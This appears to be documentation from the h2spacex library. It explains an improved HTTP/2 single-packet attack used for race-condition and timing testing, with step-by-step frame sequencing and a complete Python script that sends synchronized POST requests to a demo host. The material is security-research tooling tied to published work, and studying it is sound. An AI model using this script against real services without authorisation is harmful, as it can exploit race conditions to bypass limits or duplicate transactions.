# Improved Single Packet Attack Method (BH-2024)
In this method you have to send a PING frame, before sending the requests:
1. Setup Connection
2. **Send a PING frame**  <-- Important
3. For Requests without Body:
   1. send headers
   2. withhold an empty data frame
4. For Requests with Body:
   1. Send headers, and body except the final byte
   2. withhold a data frame containing the final byte
5. wait for 100ms
6. send a ping frame
7. send the final frames

![Improved Version Image](https://github.com/user-attachments/assets/bf7bf88c-937a-4a95-899b-990bc6fc6a23)

```python
h2_conn.setup_connection()
h2_conn.send_ping_frame()  <--- Important Line  

h2_conn.send_frames(temp_headers_bytes)
sleep(0.1)
h2_conn.send_ping_frame()
h2_conn.send_frames(temp_data_bytes)  # last frames with last bytes
```

## Full Code

```python
from h2spacex import H2OnTlsConnection
from time import sleep
from h2spacex import h2_frames

h2_conn = H2OnTlsConnection(
    hostname='http2.github.io',
    port_number=443
)

headers = """accept: */*
content-type: application/x-www-form-urlencoded
...
"""

body = """BODY
DATA...
...
"""
stream_ids_list = h2_conn.generate_stream_ids(number_of_streams=5)

all_headers_frames = []  # all headers frame + data frames which have not the last byte
all_data_frames = []  # all data frames which contain the last byte

for s_id in stream_ids_list:

    header_frames_without_last_byte, last_data_frame_with_last_byte = h2_conn.create_single_packet_http2_post_request_frames(
        method='POST',
        headers_string=headers,
        scheme='https',
        stream_id=s_id,
        authority="http2.github.io",
        body=body,
        path='/somePath'
    )
    
    all_headers_frames.append(header_frames_without_last_byte)
    all_data_frames.append(last_data_frame_with_last_byte)
    
# concatenate all headers bytes
temp_headers_bytes = b''
for h in all_headers_frames:
    temp_headers_bytes += bytes(h)

# concatenate all data frames which have last byte
temp_data_bytes = b''
for d in all_data_frames:
    temp_data_bytes += bytes(d)    

h2_conn.setup_connection()
h2_conn.send_ping_frame()  # important line (in improved version of single packet attack)  
    
# send header frames
h2_conn.send_frames(temp_headers_bytes)

# wait some time
sleep(0.1)

# send ping frame to warm up connection
h2_conn.send_ping_frame()

# send remaining data frames
h2_conn.send_frames(temp_data_bytes)

# parse response frames
resp = h2_conn.read_response_from_socket(_timeout=3)
frame_parser = h2_frames.FrameParser(h2_connection=h2_conn)
frame_parser.add_frames(resp)
frame_parser.show_response_of_sent_requests()

# close the connection to stop response parsing and exit the script
h2_conn.close_connection()
```

## Reference of Improved Method:
- [Listen to the whispers: web timing attacks that actually work](https://portswigger.net/research/listen-to-the-whispers-web-timing-attacks-that-actually-work)
